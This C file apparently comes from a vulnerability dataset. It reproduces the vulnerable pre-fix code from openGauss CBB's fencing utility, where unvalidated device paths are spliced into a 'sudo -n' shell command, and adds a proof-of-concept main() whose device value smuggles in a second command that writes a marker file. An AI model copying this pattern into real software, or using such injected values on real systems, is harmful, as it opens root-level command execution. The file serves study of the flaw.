/*
 * Repo: opengauss-mirror/CBB ("Common Base Bundle", openGauss's
 * cluster-manager utility library)
 * Commit: c7d6aab05a... ("fix: sanitize popen inputs in cm_iofence
 * multibus functions")
 * CVE: none
 * Original file: src/cm_utils/cm_iofence.c
 * Original functions: cm_iof_multibus_register(), cm_iof_exec_cmd()
 *
 * Bug: cm_iof_multibus_register() builds a SCSI multibus-fencing
 * shell command line by splicing three caller-supplied strings
 * (`mpathpersist_path`, `log_path`, `iof_dev` -- all ultimately
 * sourced from the cluster's storage/device configuration) directly
 * into a format string, with NO validation for shell metacharacters:
 *
 *     snprintf_s(cmd, sizeof(cmd), sizeof(cmd) - 1,
 *         "sudo -n %s %s --out --register --device=%s --param-sark=%d 2>&1",
 *         mpathpersist_path, log_path, iof_dev, sark);
 *     return cm_iof_exec_cmd(cmd);
 *
 * and `cm_iof_exec_cmd()` runs that string with `popen(cmd, "r")` --
 * i.e. through `/bin/sh -c`. Because the whole line is already
 * prefixed with `sudo -n`, any shell metacharacter smuggled into
 * `iof_dev` (a SCSI device path derived from storage configuration
 * the fencing subsystem trusts) -- `;`, `$(...)`, backticks, `|` --
 * is interpreted by the shell and runs WITH ROOT PRIVILEGES via
 * sudo, a classic CWE-78 OS command injection. Fixed by adding
 * `cm_iof_validate_path()`, which rejects any of the three path
 * arguments containing special/shell characters before the command
 * string is ever built.
 *
 * Verification: compiled with gcc; the crafted `iof_dev` value below
 * causes the constructed command to run an attacker-chosen shell
 * command (here, writing a marker file) in addition to the intended
 * `mpathpersist` invocation, confirming the shell-injection mechanism
 * (popen() replaced by system() here purely to keep the
 * fully-standalone fragment portable/no PATH dependency on a real
 * `mpathpersist` binary).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define MULTIBUS_MAX_CMD_LEN 1024

/* --- BEFORE (vulnerable) snippet begins: src/cm_utils/cm_iofence.c --- */
static int
cm_iof_exec_cmd(const char *cmd)
{
    /* Real code: FILE *fp = popen(cmd, "r"); ... pclose(fp);
     * Using system() here is equivalent for this fragment's purpose
     * -- both hand `cmd` to /bin/sh -c. */
    return system(cmd);
}

static int
cm_iof_multibus_register(const char *mpathpersist_path, const char *log_path,
                          const char *iof_dev, long sark)
{
    char cmd[MULTIBUS_MAX_CMD_LEN];

    /* CWE-78: iof_dev (and mpathpersist_path/log_path) are spliced
     * unescaped into a command line that already carries "sudo -n",
     * with no check for shell metacharacters. */
    int n = snprintf(cmd, sizeof(cmd),
                      "sudo -n %s %s --out --register --device=%s --param-sark=%ld 2>&1",
                      mpathpersist_path, log_path, iof_dev, sark);
    if (n < 0 || (size_t) n >= sizeof(cmd)) {
        return -1;
    }

    return cm_iof_exec_cmd(cmd);
}
/* --- BEFORE (vulnerable) snippet ends --- */

int main(void)
{
    /* Simulates an iof_dev (SCSI device path) value drawn from
     * storage/cluster configuration that embeds shell
     * metacharacters. */
    const char *mpathpersist_path = "/usr/bin/mpathpersist_dss.sh";
    const char *log_path = "/var/log/dss/iofence.log";
    const char *iof_dev = "/dev/sdb; touch /tmp/pwned_by_iof_dev #";

    cm_iof_multibus_register(mpathpersist_path, log_path, iof_dev, 12345);

    return 0;
}
